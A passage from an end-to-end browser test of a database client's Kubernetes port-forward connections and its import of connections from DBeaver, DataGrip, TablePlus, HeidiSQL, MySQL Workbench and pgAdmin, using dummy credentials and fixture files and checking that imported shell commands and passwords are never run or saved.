    await wizard.getByLabel("Name", { exact: true }).fill("PG in Kubernetes");
    await wizard.getByLabel("Database", { exact: true }).fill("spelaion");
    await wizard.getByLabel("User", { exact: true }).fill("spelaion");
    await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
    await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
    await wizard.getByRole("tab", { name: "Options" }).click();
    await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
    await wizard.getByRole("tab", { name: "Kubernetes" }).click();
    const kube = wizard.locator("#connection-tab-kubernetes");
    await kube.getByRole("checkbox", { name: "Connect through kubectl port-forward" }).check();
    await kube.getByLabel("Kubeconfig file").fill(process.env.SPELAION_TEST_K8S);
    await kube.getByLabel("Kubeconfig file").blur();
    // Every list comes from kubectl: contexts, namespaces, names of the type, ports.
    await kube.getByLabel("Context").locator("option", { hasText: "kind-spelaion-test" }).waitFor({ state: "attached" });
    await kube.getByLabel("Context").selectOption("kind-spelaion-test");
    await kube.getByLabel("Namespace").locator("option[value='spelaion-test']").waitFor({ state: "attached" });
    await kube.getByLabel("Namespace").selectOption("spelaion-test");
    await kube.getByLabel("Resource type").selectOption("pod");
    await kube.getByLabel("Resource name").locator("option", { hasText: /^postgres-/ }).first().waitFor({ state: "attached" });
    // A deployment's ports are its containers' ports, named after the container.
    await kube.getByLabel("Resource type").selectOption("deployment");
    await kube.getByLabel("Resource name").locator("option[value='postgres']").waitFor({ state: "attached" });
    await kube.getByLabel("Resource name").selectOption("postgres");
    await kube.getByLabel("Resource port").locator("option", { hasText: "5432 (postgres)" }).waitFor({ state: "attached" });
    assert.equal(await kube.getByLabel("Resource port").inputValue(), "5432");
    await kube.getByLabel("Resource type").selectOption("svc");
    await kube.getByLabel("Resource name").locator("option[value='postgres']").waitFor({ state: "attached" });
    await kube.getByLabel("Resource name").selectOption("postgres");
    await shot("14b-kubernetes-tab");
    // The SSH tunnel and Kubernetes exclude each other.
    await wizard.getByRole("tab", { name: "SSH" }).click();
    assert.equal(await wizard.getByRole("checkbox", { name: "Connect through a network profile (SSH tunnel or proxy)" }).isChecked(), false);
    await wizard.getByRole("button", { name: "Test connection" }).click();
    await wizard.locator(".test-result", { hasText: /Connected · 17\./ }).waitFor();
    await wizard.getByRole("button", { name: "Save", exact: true }).click();
    await wizard.waitFor({ state: "detached" });
    const kubeFile = readFileSync(join(userDir, "connections", "pg-in-kubernetes.toml"), "utf8");
    assert.match(kubeFile, /\[kubernetes\]/);
    assert.match(kubeFile, /context = "kind-spelaion-test"/);
    assert.match(kubeFile, /namespace = "spelaion-test"/);
    assert.match(kubeFile, /resource = "svc\/postgres"/);
    assert.doesNotMatch(kubeFile, /^tunnel/m);

    // Editing shows the saved choice.
    await (await connectionMenu("PG in Kubernetes")).getByRole("menuitem", { name: "Edit…" }).click();
    wizard = page.locator(".modal.wizard").first();
    await wizard.getByRole("tab", { name: "Kubernetes" }).click();
    const editKube = wizard.locator("#connection-tab-kubernetes");
    assert.equal(await editKube.getByRole("checkbox", { name: "Connect through kubectl port-forward" }).isChecked(), true);
    assert.equal(await editKube.getByLabel("Namespace").inputValue(), "spelaion-test");
    assert.equal(await editKube.getByLabel("Resource name").inputValue(), "postgres");
    await wizard.getByRole("button", { name: "Cancel" }).click();
    await wizard.waitFor({ state: "detached" });

    panel = await newQuery("PG in Kubernetes", "select current_database() as db, inet_server_port() as port;");
    await run(panel);
    await page.getByRole("dialog").getByText("Password for PG in Kubernetes").waitFor();
    await page.getByLabel("Password", { exact: true }).fill("spelaion");
    await page.getByRole("button", { name: "Connect", exact: true }).click();
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();

    step("Kubernetes network profile: a cluster's settings shared, the resource chosen per connection");
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    wizard = page.locator(".modal.wizard").first();
    await wizard.locator(".engine-card", { hasText: "PostgreSQL" }).click();
    await wizard.getByLabel("Name", { exact: true }).fill("PG via cluster profile");
    await wizard.getByLabel("Database", { exact: true }).fill("spelaion");
    await wizard.getByLabel("User", { exact: true }).fill("spelaion");
    await wizard.getByRole("checkbox", { name: "Save password" }).uncheck();
    await wizard.getByLabel("Password", { exact: true }).fill("spelaion");
    await wizard.getByRole("tab", { name: "Options" }).click();
    await wizard.getByRole("radio", { name: "Personal", exact: true }).check();
    await wizard.getByRole("tab", { name: "Kubernetes" }).click();
    const viaProfile = wizard.locator("#connection-tab-kubernetes");
    await viaProfile.getByRole("checkbox", { name: "Connect through kubectl port-forward" }).check();
    await viaProfile.getByRole("button", { name: "New profile…" }).click();
    const profileEditor = page.locator(".tunnel-editor");
    await profileEditor.waitFor();
    assert.equal(await profileEditor.getByRole("radio", { name: "Kubernetes", exact: true }).isChecked(), true);
    await profileEditor.getByLabel("Profile name").fill("Test cluster");
    await profileEditor.getByRole("radio", { name: "Personal", exact: true }).check();
    await profileEditor.getByLabel("Kubeconfig file").fill(process.env.SPELAION_TEST_K8S);
    await profileEditor.getByLabel("Kubeconfig file").blur();
    await profileEditor.getByLabel("Context").locator("option", { hasText: "kind-spelaion-test" }).waitFor({ state: "attached" });
    await profileEditor.getByLabel("Context").selectOption("kind-spelaion-test");
    await profileEditor.getByLabel("Namespace").locator("option[value='spelaion-test']").waitFor({ state: "attached" });
    await profileEditor.getByLabel("Namespace").selectOption("spelaion-test");
    // The resource is left to each connection.
    assert.equal(await profileEditor.getByLabel("Resource name").inputValue(), "");
    await shot("14d-kubernetes-profile");
    {
      // The same form in the dark theme, without closing it.
      await darkShot("14d-kubernetes-profile-dark");
    }
    await profileEditor.getByRole("button", { name: "Save", exact: true }).click();
    await profileEditor.waitFor({ state: "detached" });
    // What the profile sets is shown and locked; the connection chooses the resource.
    assert.equal(await viaProfile.getByLabel("Kubernetes profile").inputValue(), "test-cluster");
    assert.equal(await viaProfile.getByLabel("Context").isDisabled(), true);
    assert.equal(await viaProfile.getByLabel("Namespace").inputValue(), "spelaion-test");
    assert.equal(await viaProfile.getByLabel("Kubeconfig file").isDisabled(), true);
    await viaProfile.getByLabel("Resource name").locator("option[value='postgres']").waitFor({ state: "attached" });
    await viaProfile.getByLabel("Resource name").selectOption("postgres");
    await viaProfile.getByLabel("Resource port").locator("option[value='5432']").waitFor({ state: "attached" });
    await shot("14e-kubernetes-tab-with-profile");
    {
      // The same form in the dark theme, without closing it.
      await darkShot("14e-kubernetes-tab-with-profile-dark");
    }
    // Only SSH profiles are offered in the SSH tab.
    await wizard.getByRole("tab", { name: "SSH" }).click();
    assert.equal(await wizard.locator("#connection-tab-ssh").getByLabel("Network profile", { exact: true }).locator("option[value='test-cluster']").count(), 0);
    await wizard.getByRole("button", { name: "Test connection" }).click();
    await wizard.locator(".test-result", { hasText: /Connected · 17\./ }).waitFor();
    await wizard.getByRole("button", { name: "Save", exact: true }).click();
    await wizard.waitFor({ state: "detached" });
    const profileFile = readFileSync(join(userDir, "tunnels", "test-cluster.toml"), "utf8");
    assert.match(profileFile, /\[kubernetes\]/);
    assert.match(profileFile, /namespace = "spelaion-test"/);
    assert.doesNotMatch(profileFile, /resource/);
    const viaProfileFile = readFileSync(join(userDir, "connections", "pg-via-cluster-profile.toml"), "utf8");
    assert.match(viaProfileFile, /^tunnel = "test-cluster"/m);
    assert.match(viaProfileFile, /resource = "svc\/postgres"/);
    assert.doesNotMatch(viaProfileFile, /kubeconfig|namespace|context/);
    // Settings → Network lists it with its route and the connection that uses it.
    await withSettings("network", async (settings) => {
      const profileRow = settings.getByRole("listitem", { name: "test-cluster" });
      await profileRow.waitFor();
      assert.match(await profileRow.innerText(), /Kubernetes: kind-spelaion-test \/ spelaion-test \/ …/);
      assert.match(await profileRow.innerText(), /Used by: PG via cluster profile/);
    });
    panel = await newQuery("PG via cluster profile", "select current_database() as db;");
    await run(panel);
    await page.getByRole("dialog").getByText("Password for PG via cluster profile").waitFor();
    await page.getByLabel("Password", { exact: true }).fill("spelaion");
    await page.getByRole("button", { name: "Connect", exact: true }).click();
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  }

  // Needs (e2e/steps.mjs): deletes Shop copy, which the add connection step saved.
  step("delete a connection: confirmation, its tab is left without a connection", { needs: ["add connection: catalog by category, test and save (personal, nothing in the repo)"] });
  await (await connectionMenu("Shop copy")).getByRole("menuitem", { name: "Delete…" }).click();
  const confirm = page.getByRole("dialog", { name: "Delete connection?" });
  await confirm.getByText("only this computer is affected").waitFor();
  await shot("13b-delete-connection");
  await confirm.getByRole("button", { name: "Delete connection", exact: true }).click();
  await confirm.waitFor({ state: "detached" });
  await page.locator(".connection-row", { hasText: "Shop copy" }).waitFor({ state: "detached" });
  assert.ok(!existsSync(join(userDir, "connections", "shop-copy.toml")));

  // Needs (e2e/steps.mjs): finds PG through proxy, which the SOCKS5 step made.
  step("import from DBeaver: its files (made here, never the user's), passwords kept out", { needs: ["a SOCKS5 proxy alone as the tunnel: its password asked, never stored in a file"] });
  {
    // A DBeaver workspace like the one DBeaver writes, credentials encrypted the same way.
    const dbeaverDir = join(userDir, "dbeaver", "General", ".dbeaver");
    mkdirSync(dbeaverDir, { recursive: true });
    writeFileSync(
      join(dbeaverDir, "data-sources.json"),
      JSON.stringify({
        folders: {},
        connections: {
          "sqlite_jdbc-1": { provider: "sqlite", driver: "sqlite_jdbc", name: "Shop via DBeaver", configuration: { database: join(demo, "data", "shop.db"), type: "dev" } },
          "postgres-jdbc-2": {
            provider: "postgresql",
            driver: "postgres-jdbc",
            name: "Docker PG via DBeaver",
            configuration: {
              host: "127.0.0.1",
              port: "15432",
              database: "spelaion",
              type: "dev",
              // Its shell commands (DataSourceSerializerModern's "events"): listed, never run.
              events: {
                BEFORE_CONNECT: { enabled: true, "show-panel": true, "wait-process": false, "terminate-at-disconnect": false, pauseAfterExecute: 0, command: "vpn-up.cmd --profile office" },
                AFTER_CONNECT: { enabled: false, "show-panel": true, "wait-process": false, "terminate-at-disconnect": false, pauseAfterExecute: 0, command: "notify-send connected" },
                AFTER_DISCONNECT: { enabled: true, "show-panel": true, "wait-process": false, "terminate-at-disconnect": false, pauseAfterExecute: 0, command: "psql postgresql://app:hunter2@127.0.0.1:15432/spelaion" },
              },
            },
          },
          "postgres-jdbc-3": {
            provider: "postgresql",
            driver: "postgres-jdbc",
            name: "PG behind bastion via DBeaver",
            configuration: {
              host: "postgres",
              port: "5432",
              database: "spelaion",
              type: "prod",
              handlers: { ssh_tunnel: { type: "TUNNEL", enabled: true, properties: { host: "127.0.0.1", port: 2221, authType: "PASSWORD" } } },
            },
          },
          "oracle_thin-4": { provider: "oracle", driver: "oracle_thin", name: "Old Oracle", configuration: { host: "ora", port: "1521" } },
        },
      }),
    );
    const credentials = JSON.stringify({
      "postgres-jdbc-2": { "#connection": { user: "spelaion", password: "spelaion" } },
      "postgres-jdbc-3": { "#connection": { user: "spelaion", password: "spelaion" }, "network/ssh_tunnel": { user: "tester", password: "not-saved" } },
    });
    const key = Buffer.from([0xba, 0xbb, 0x4a, 0x9f, 0x77, 0x4a, 0xb8, 0x53, 0xc9, 0x6c, 0x2d, 0x65, 0x3d, 0xfe, 0x54, 0x4a]);
    const iv = Buffer.alloc(16, 7);
    const cipher = createCipheriv("aes-128-cbc", key, iv);
    writeFileSync(join(dbeaverDir, "credentials-config.json"), Buffer.concat([iv, cipher.update(credentials), cipher.final()]));
    await page.evaluate((dir) => (window.__spelaionImportDirs = { dbeaver: dir }), join(userDir, "dbeaver"));

    // From the sidebar (SDB-446): the Add button's arrow opens the other ways in; its menu item
    // opens the list of clients, each with what the core found of it on this computer.
    const moreWays = page.getByRole("button", { name: "More ways to add connections" });
    await moreWays.press("Enter");
    const addMenu = page.getByRole("menu", { name: "More ways to add connections" });
    const importItem = addMenu.getByRole("menuitem", { name: "Import connections from another client…" });
    assert.ok(await importItem.evaluate(el => el === document.activeElement));
    await page.keyboard.press("Escape");
    await addMenu.waitFor({ state: "detached" });
    assert.ok(await moreWays.evaluate(el => el === document.activeElement));
    await moreWays.click();
    await importItem.click();
    const importer = page.locator(".modal.wizard");
    await importer.getByRole("heading", { name: "Import connections" }).waitFor();
    const clients = importer.getByRole("list", { name: "Clients to import from" });
    const dbeaverRow = clients.getByRole("listitem", { name: "DBeaver" });
    await dbeaverRow.getByText("4 connections found", { exact: true }).waitFor();
    // Clients with connections come first; one that is not here says so, and can still be chosen.
    await clients.getByRole("listitem", { name: "Beekeeper Studio" }).getByText("Not found on this computer").waitFor();
    await clients.getByRole("listitem", { name: "Beekeeper Studio" }).getByRole("button", { name: "Choose folder…" }).waitFor();
    assert.equal(await clients.getByRole("listitem").first().getAttribute("aria-label"), "DBeaver");
    await shot("13b-import-sources");
    await dbeaverRow.getByRole("button", { name: "Import from DBeaver" }).click();
    await importer.getByRole("heading", { name: "Import from DBeaver" }).waitFor();
    const list = importer.getByRole("list", { name: "DBeaver connections" });
    await list.getByRole("listitem").nth(3).waitFor();
    assert.ok(await list.getByRole("checkbox", { name: "Old Oracle" }).isDisabled());
    assert.ok(await list.getByRole("checkbox", { name: "Shop via DBeaver" }).isChecked());
    await list.getByRole("listitem").filter({ hasText: "PG behind bastion via DBeaver" }).getByText("SSH tester@127.0.0.1:2221").waitFor();
    await list.getByRole("listitem").filter({ hasText: "Docker PG via DBeaver" }).getByText("password saved", { exact: false }).waitFor();
    // Its enabled shell commands are listed as not imported, the one with a password without it.
    const dockerPg = list.getByRole("listitem").filter({ hasText: "Docker PG via DBeaver" });
    await dockerPg.getByText("2 settings are not imported").click();
    await dockerPg.getByText("Shell command before connecting (never run here): vpn-up.cmd --profile office").waitFor();
    await dockerPg.getByText("Shell command after disconnecting (never run here): a command (it seems to hold a password)").waitFor();
    assert.equal(await dockerPg.getByText("hunter2", { exact: false }).count(), 0);
    assert.equal(await dockerPg.getByText("notify-send", { exact: false }).count(), 0);
    await importer.getByRole("radio", { name: "Personal", exact: true }).check();
    // Both reach databases the personal connections already reach: left out until picked.
    await list.getByRole("listitem").filter({ hasText: "Docker PG via DBeaver" }).getByText("Already in SpelaionDB as Docker PG (edited)").waitFor();
    await list.getByRole("listitem").filter({ hasText: "PG behind bastion via DBeaver" }).getByText("Already in SpelaionDB as PG through proxy").waitFor();
    assert.ok(!(await list.getByRole("checkbox", { name: "Docker PG via DBeaver" }).isChecked()));
    for (const name of ["Docker PG via DBeaver", "PG behind bastion via DBeaver"]) {
      await importer.getByRole("combobox", { name: `What to do with ${name}` }).selectOption({ label: "Import it as a copy" });
    }
    // Never the user's real keychain from the smoke test: passwords are asked instead.
    await importer.getByRole("checkbox", { name: "Store the passwords DBeaver saved in the system keychain" }).uncheck();
    await shot("13c-import-dbeaver");
    await importer.getByRole("button", { name: "Import 3 connections" }).click();
    await importer.getByRole("status").filter({ hasText: "Imported 3 connections. Created 1 network profile." }).waitFor();
    await shot("13d-import-dbeaver-done");
    await importer.getByRole("button", { name: "Done", exact: true }).click();
    await importer.waitFor({ state: "detached" });
    for (const name of ["Shop via DBeaver", "Docker PG via DBeaver", "PG behind bastion via DBeaver"]) {
      await page.locator(".connection-row", { hasText: name }).waitFor();
    }
    // Nothing secret in the new files; the SQLite one works right away.
    const files = ["shop-via-dbeaver.toml", "docker-pg-via-dbeaver.toml", "pg-behind-bastion-via-dbeaver.toml"].map((f) =>
      readFileSync(join(userDir, "connections", f), "utf8"),
    );
    assert.ok(files.every((text) => !text.includes("spelaion\"\npassword") && !text.includes("not-saved")));
    assert.ok(files.every((text) => !text.includes("vpn-up") && !text.includes("hunter2")));
    assert.ok(existsSync(join(userDir, "tunnels", "tester-127-0-0-1.toml")));
    panel = await newQuery("Shop via DBeaver", "select count(*) as products from product;");
    await run(panel);
    await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
    await page.evaluate(() => delete window.__spelaionImportDirs);
  }

  // Needs (e2e/steps.mjs): finds analytics, which the DuckDB step made.
  step("import from DataGrip: files a real DataGrip wrote (the repository's fixtures), duplicates and what is not imported", { needs: ["DuckDB: a new database file, nested types as DuckDB writes them, two tabs on one file"] });
  {
    // SPELAION_JETBRAINS_DIR points the app at the fixtures' JetBrains folder (SSH
    // configurations), never the user's; the project is picked like a folder.
    await page.evaluate((dir) => (window.__spelaionImportDirs = { datagrip: dir }), datagripProject);
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    await page.getByRole("button", { name: "Import connections from another client…" }).click();
    await page.getByRole("button", { name: "Import from DataGrip", exact: true }).click();
    const importer = page.locator(".modal.wizard");
    await importer.getByRole("heading", { name: "Import from DataGrip" }).waitFor();
    const list = importer.getByRole("list", { name: "DataGrip connections" });
    const item = (name) => list.getByRole("listitem").filter({ has: page.getByRole("checkbox", { name, exact: true }) });
    // Duplicates are looked for where the import goes: the personal connections here.
    await importer.getByRole("radio", { name: "Personal", exact: true }).check();
    await item("PG via bastion").getByText("SSH spelaion@127.0.0.1:2221").waitFor();
    await item("Orders PG").getByText("TLS require", { exact: false }).waitFor();
    for (const name of ["Shop MySQL", "Shop MariaDB", "Reports MSSQL", "Local file"]) {
      assert.ok(await list.getByRole("checkbox", { name, exact: true }).isChecked(), `${name} is chosen`);
    }
    // The DBeaver import above made "Docker PG via DBeaver" (127.0.0.1:15432/spelaion as
    // spelaion) and "PG behind bastion via DBeaver" (postgres:5432/spelaion as spelaion):
    // DataGrip's "Orders PG" and "PG via bastion" reach the same databases, so they start left out.
    await item("Orders PG").getByText("Already in SpelaionDB as Docker PG via DBeaver").waitFor();
    await item("PG via bastion").getByText("Already in SpelaionDB as PG behind bastion via DBeaver").waitFor();
    assert.ok(!(await list.getByRole("checkbox", { name: "Orders PG", exact: true }).isChecked()));
    assert.ok(!(await list.getByRole("checkbox", { name: "PG via bastion", exact: true }).isChecked()));
    // DataGrip's "Analytics" has the name of the personal "analytics" (DuckDB, another file).
    await item("Analytics").getByText("Already in SpelaionDB as analytics").waitFor();
    assert.ok(!(await list.getByRole("checkbox", { name: "Analytics", exact: true }).isChecked()));
    // Nothing is dropped silently: Orders PG's password is in DataGrip's KeePass database.
    await item("Orders PG").getByText("1 setting is not imported").click();
    await item("Orders PG").getByText("KeePass database", { exact: false }).waitFor();
    await importer.getByRole("combobox", { name: "What to do with Orders PG" }).selectOption({ label: "Replace Docker PG via DBeaver" });
    await importer.getByRole("combobox", { name: "What to do with PG via bastion" }).selectOption({ label: "Import it as a copy" });
    await importer.getByRole("combobox", { name: "What to do with Analytics" }).selectOption({ label: "Import it as a copy" });
    await importer.getByRole("textbox", { name: "Put them in" }).fill("DataGrip");
    await importer.getByRole("checkbox", { name: "Store the passwords DataGrip saved in the system keychain" }).waitFor({ state: "detached" });
    await shot("sdb-50-import-datagrip");
    await importer.getByRole("button", { name: "Import 7 connections" }).click();
    await importer
      .getByRole("status")
      .filter({ hasText: "Imported 6 connections. Replaced 1 connection. Created 1 network profile." })
      .waitFor();
    await shot("sdb-50-import-datagrip-done");
    await importer.getByRole("button", { name: "Done", exact: true }).click();
    await importer.waitFor({ state: "detached" });
    await page.locator(".connection-row", { hasText: "PG via bastion" }).first().waitFor();
    for (const file of ["pg-via-bastion", "shop-mysql", "shop-mariadb", "reports-mssql", "local-file", "analytics"]) {
      assert.ok(existsSync(join(userDir, "connections", "datagrip", `${file}.toml`)), file);
    }
    assert.ok(existsSync(join(userDir, "tunnels", "spelaion-127-0-0-1.toml")));
    // Replaced in place: DBeaver's name and folder stay, DataGrip's TLS comes in.
    const replaced = readFileSync(join(userDir, "connections", "docker-pg-via-dbeaver.toml"), "utf8");
    assert.match(replaced, /name = "Docker PG via DBeaver"/);
    assert.match(replaced, /ca\.crt/);
    await page.evaluate(() => delete window.__spelaionImportDirs);
  }

  step("import from TablePlus: its encrypted export (a real one, the repository's fixture), opened with its password");
  {
    const exportFile = join(tableplusFixtures, "export.tableplusconnection");
    await page.evaluate((file) => (window.__spelaionImportDirs = { tableplus: file }), exportFile);
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    await page.getByRole("button", { name: "Import connections from another client…" }).click();
    // The list does not open the encrypted export to count it (SDB-446).
    await page.getByRole("listitem", { name: "TablePlus" }).getByText("An encrypted export", { exact: false }).waitFor();
    await page.getByRole("button", { name: "Import from TablePlus", exact: true }).click();
    const importer = page.locator(".modal.wizard");
    await importer.getByRole("heading", { name: "Import from TablePlus" }).waitFor();
    // The export is encrypted: nothing is listed until its password opens it.
    await importer.getByText("This file is encrypted.", { exact: false }).waitFor();
    const password = importer.getByLabel("Export password");
    await password.fill("not-the-password");
    await importer.getByRole("button", { name: "Open", exact: true }).click();
    await importer.getByRole("alert").filter({ hasText: "That password does not open this file." }).waitFor();
    await shot("sdb-51-import-tableplus-password");
    await password.fill("fixture-export-pw");
    await importer.getByRole("button", { name: "Open", exact: true }).click();
    const list = importer.getByRole("list", { name: "TablePlus connections" });
    const item = (name) => list.getByRole("listitem").filter({ has: page.getByRole("checkbox", { name, exact: true }) });
    await importer.getByRole("radio", { name: "Personal", exact: true }).check();
    // Its production tag is our Production type; the password it exported comes along.
    await item("Orders PG").locator(".conn-import-detail").filter({ hasText: "TLS verify-ca · prod · password saved" }).waitFor();
    await item("PG via bastion").getByText("SSH spelaion@127.0.0.1:2221").waitFor();
    // Its bootstrap commands are the connection's setup statements, shown before importing and
    // checked by the core (SDB-104): this one only sets the search path, so it passes on
    // Production.
    // Shown open, verbatim, before anything is imported.
    await item("Orders PG").getByText("Setup statements: run on every new session").waitFor();
    await item("Orders PG").getByText("SET search_path TO app, public;", { exact: true }).waitFor();
    // The SSH key's contents are never kept: the preview says what to do instead.
    await item("PG via bastion").getByText("setting is not imported", { exact: false }).click();
    await item("PG via bastion").getByText("carries the private key itself", { exact: false }).waitFor();
    const names = ["Orders PG", "Shop MySQL", "Shop MariaDB", "Reports MSSQL", "Local file", "Analytics", "PG via bastion"];
    // The DataGrip import above made connections with these names: import them as copies.
    for (const name of names) {
      const duplicate = importer.getByRole("combobox", { name: `What to do with ${name}` });
      if (await duplicate.count()) await duplicate.selectOption({ label: "Import it as a copy" });
      else await list.getByRole("checkbox", { name, exact: true }).check();
    }
    await importer.getByRole("textbox", { name: "Put them in" }).fill("TablePlus");
    await importer.getByRole("checkbox", { name: "Store the passwords TablePlus saved in the system keychain" }).uncheck();
    await shot("sdb-51-import-tableplus");
    await importer.getByRole("button", { name: "Import 7 connections" }).click();
    await importer.getByRole("status").filter({ hasText: "Imported 7 connections." }).waitFor();
    await shot("sdb-51-import-tableplus-done");
    await importer.getByRole("button", { name: "Done", exact: true }).click();
    await importer.waitFor({ state: "detached" });
    // Its "Prod" group is a folder inside the one chosen.
    const files = readdirSync(join(userDir, "connections", "tableplus"), { recursive: true }).filter((f) => String(f).endsWith(".toml"));
    assert.equal(files.length, 7, files.join(", "));
    const orders = files.find((f) => String(f).startsWith("prod"));
    assert.ok(orders, files.join(", "));
    const text = readFileSync(join(userDir, "connections", "tableplus", String(orders)), "utf8");
    assert.match(text, /env = "prod"/);
    assert.match(text, /SET search_path TO app, public;/);
    for (const file of files) {
      assert.doesNotMatch(readFileSync(join(userDir, "connections", "tableplus", String(file)), "utf8"), /fake-password-123/);
    }
    await page.evaluate(() => delete window.__spelaionImportDirs);
  }

  step("import from HeidiSQL: real portable settings, folders and SSH");
  {
    const exportFile = join(root, "crates/spelaion-config/tests/fixtures/heidisql/heidisql-12.22.txt");
    await page.evaluate((file) => (window.__spelaionImportDirs = { heidisql: file }), exportFile);
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    await page.getByRole("button", { name: "Import connections from another client…" }).click();
    await page.getByRole("button", { name: "Import from HeidiSQL", exact: true }).click();
    const importer = page.locator(".modal.wizard");
    await importer.getByRole("heading", { name: "Import from HeidiSQL" }).waitFor();
    const list = importer.getByRole("list", { name: "HeidiSQL connections" });
    const item = (name) => list.getByRole("listitem").filter({ has: page.getByRole("checkbox", { name, exact: true }) });
    await item("Local").getByText("Examples").waitFor();
    await item("SSH").getByText("SSH tunnel-user@bastion.example.test:2222", { exact: false }).waitFor();
    await importer.getByRole("radio", { name: "Personal", exact: true }).check();
    for (const name of ["Local", "SSH"]) {
      const duplicate = importer.getByRole("combobox", { name: `What to do with ${name}` });
      if (await duplicate.count()) await duplicate.selectOption({ label: "Import it as a copy" });
      else await list.getByRole("checkbox", { name, exact: true }).check();
    }
    await importer.getByRole("textbox", { name: "Put them in" }).fill("HeidiSQL");
    await importer.getByRole("checkbox", { name: "Store the passwords HeidiSQL saved in the system keychain" }).waitFor({ state: "detached" });
    await shot("sdb-52-import-heidisql");
    await importer.getByRole("button", { name: "Import 2 connections" }).click();
    await importer.getByRole("status").filter({ hasText: "Imported 2 connections." }).waitFor();
    await importer.getByRole("button", { name: "Done", exact: true }).click();
    await importer.waitFor({ state: "detached" });
    const files = readdirSync(join(userDir, "connections", "heidisql"), { recursive: true }).filter((f) => String(f).endsWith(".toml"));
    assert.equal(files.length, 2, files.join(", "));
    assert.ok(files.every((file) => String(file).startsWith("examples")), files.join(", "));
    await page.evaluate(() => delete window.__spelaionImportDirs);
  }

  step("import from MySQL Workbench: the connections.xml a real Workbench wrote, its group, SSH tunnel, TLS and what is not imported");
  {
    // SPELAION_WORKBENCH_DIR is Workbench's folder here: nothing to pick.
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    await page.getByRole("button", { name: "Import connections from another client…" }).click();
    await page.getByRole("button", { name: "Import from MySQL Workbench", exact: true }).click();
    const importer = page.locator(".modal.wizard");
    await importer.getByRole("heading", { name: "Import from MySQL Workbench" }).waitFor();
    const list = importer.getByRole("list", { name: "MySQL Workbench connections" });
    const item = (name) => list.getByRole("listitem").filter({ has: page.getByRole("checkbox", { name, exact: true }) });
    await importer.getByRole("radio", { name: "Personal", exact: true }).check();
    await item("Orders via bastion").getByText("SSH spelaion@127.0.0.1:2221").waitFor();
    await item("Shop MariaDB TLS").locator(".conn-import-detail").filter({ hasText: "TLS verify-ca" }).waitFor();
    // Workbench's "Prod/…" names are a group: a folder here.
    await item("Shop MariaDB TLS").getByText("· Prod").waitFor();
    // A named pipe cannot be opened: listed, never chosen.
    assert.ok(await list.getByRole("checkbox", { name: "Local pipe", exact: true }).isDisabled());
    await item("Local pipe").getByText("named pipe", { exact: false }).waitFor();
    // The DataGrip import above made "Shop MySQL" (127.0.0.1:13306/spelaion as spelaion).
    await item("Shop MySQL").getByText("Already in SpelaionDB as Shop MySQL").waitFor();
    assert.ok(!(await list.getByRole("checkbox", { name: "Shop MySQL", exact: true }).isChecked()));
    // Nothing is dropped silently: the SQL mode, and the password kept in Workbench's vault.
    await item("Shop MariaDB TLS").getByText("4 settings are not imported").click();
    await item("Shop MariaDB TLS").getByText("SQL mode: ANSI_QUOTES", { exact: false }).waitFor();
    await item("Shop MariaDB TLS").getByText("it is in its vault", { exact: false }).waitFor();
    await importer.getByRole("checkbox", { name: "Store the passwords MySQL Workbench saved in the system keychain" }).waitFor({ state: "detached" });
    await importer.getByRole("textbox", { name: "Put them in" }).fill("Workbench");
    await shot("sdb-53-import-workbench");
    await importer.getByRole("button", { name: "Import 2 connections" }).click();
    await importer.getByRole("status").filter({ hasText: "Imported 2 connections." }).waitFor();
    await shot("sdb-53-import-workbench-done");
    await importer.getByRole("button", { name: "Done", exact: true }).click();
    await importer.waitFor({ state: "detached" });
    const prod = join(userDir, "connections", "workbench", "prod");
    const tls = readFileSync(join(prod, "shop-mariadb-tls.toml"), "utf8");
    assert.match(tls, /verify-ca/);
    assert.match(tls, /ca\.crt/);
    const bastion = readFileSync(join(prod, "orders-via-bastion.toml"), "utf8");
    assert.match(bastion, /tunnel = "spelaion-127-0-0-1"/);
    assert.ok(!existsSync(join(userDir, "connections", "workbench", "shop-mysql.toml")));
  }

  step("import from pgAdmin: the servers file a real pgAdmin exported, its groups, SSH tunnel, TLS and the passwords it never exports");
  {
    // The export a real pgAdmin 4 wrote (crates/spelaion-config/tests/fixtures/pgadmin/README.md).
    const exportFile = join(root, "crates/spelaion-config/tests/fixtures/pgadmin/pgadmin-9.19-servers.json");
    await page.evaluate((file) => (window.__spelaionImportDirs = { pgadmin: file }), exportFile);
    await page.keyboard.press("Control+Shift+p");
    const palette = page.getByRole("dialog", { name: "Command palette" });
    await palette.getByRole("combobox").fill("Import connections from another client");
    await palette.getByRole("option", { name: /Import connections from another client/ }).click();
    // The palette's command opens the same list of clients (SDB-446).
    await page.getByRole("button", { name: "Import from pgAdmin", exact: true }).click();
    const importer = page.locator(".modal.wizard");
    await importer.getByRole("heading", { name: "Import from pgAdmin" }).waitFor();
    // An export file can be picked instead of pgAdmin's own database.
    await importer.getByRole("button", { name: "Choose export file…" }).waitFor();
    const list = importer.getByRole("list", { name: "pgAdmin connections" });
    const item = (name) => list.getByRole("listitem").filter({ has: page.getByRole("checkbox", { name, exact: true }) });
    await importer.getByRole("radio", { name: "Personal", exact: true }).check();
    await item("PG via bastion").getByText("SSH spelaion@127.0.0.1:2221").waitFor();
    await item("Orders TLS").locator(".conn-import-detail").filter({ hasText: "TLS verify-ca" }).waitFor();
    // Server groups are folders.
    await item("Orders TLS").getByText("· Production").waitFor();
    await item("Local PG").getByText("· Servers").waitFor();
    // A pg_service.conf server cannot be opened: listed, never chosen.
    assert.ok(await list.getByRole("checkbox", { name: "Analytics service", exact: true }).isDisabled());
    await item("Analytics service").getByText("pg_service.conf", { exact: false }).waitFor();
    // The DBeaver import above made a connection to the same database as these.
    await item("Local PG").getByText("Already in SpelaionDB as", { exact: false }).waitFor();
    // pgAdmin exports no passwords: the preview says each one is asked when connecting.
    await item("Orders TLS").getByText("3 settings are not imported").click();
    await item("Orders TLS").getByText("pgAdmin does not export passwords; it is asked when connecting", { exact: false }).waitFor();
    await item("Orders TLS").getByText("Role: reporting", { exact: false }).waitFor();
